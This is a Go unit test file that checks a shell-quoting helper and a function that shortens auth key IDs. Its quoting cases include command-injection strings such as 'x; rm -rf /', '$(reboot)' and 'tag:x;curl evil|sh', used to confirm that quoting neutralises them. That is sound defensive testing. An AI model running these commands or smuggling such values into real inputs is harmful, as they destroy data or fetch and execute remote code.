package server

import "testing"

func TestShq(t *testing.T) {
	cases := map[string]string{
		"alice":              "alice",
		"alice@example.com":  "alice@example.com",
		"tag:web,tag:db":     "tag:web,tag:db",
		"10.0.0.0/24":        "10.0.0.0/24",
		"":                   "''",
		"two words":          "'two words'",
		"x; rm -rf /":        "'x; rm -rf /'",
		"$(reboot)":          "'$(reboot)'",
		"`id`":               "'`id`'",
		"it's":               `'it'\''s'`,
		"a|b&c>d":            "'a|b&c>d'",
		"line\nbreak":        "'line\nbreak'",
		"tag:x;curl evil|sh": "'tag:x;curl evil|sh'",
	}
	for in, want := range cases {
		if got := shq(in); got != want {
			t.Errorf("shq(%q) = %s, want %s", in, got, want)
		}
	}
	if got := shqJoin([]string{"tag:a", "tag:b;id"}, ","); got != "tag:a,'tag:b;id'" {
		t.Errorf("shqJoin = %s", got)
	}
}

func TestShortAuthID(t *testing.T) {
	cases := map[string]string{
		"hskey-authreq-AbCdEf0123456789xyz": "hskey-authreq-AbCdEf…",
		"hskey-authreq-ab-cd-ef-gh-ij-kl":   "hskey-authreq-ab-cd-…", // hyphens inside the secret do not reveal more
		"hskey-reg-xyz123":                  "hskey-reg-xyz…",
		"0123456789abcdef":                  "012345…",
		"ab":                                "a…",
	}
	for in, want := range cases {
		if got := shortAuthID(in); got != want {
			t.Errorf("shortAuthID(%q) = %q, want %q", in, got, want)
		}
	}
}
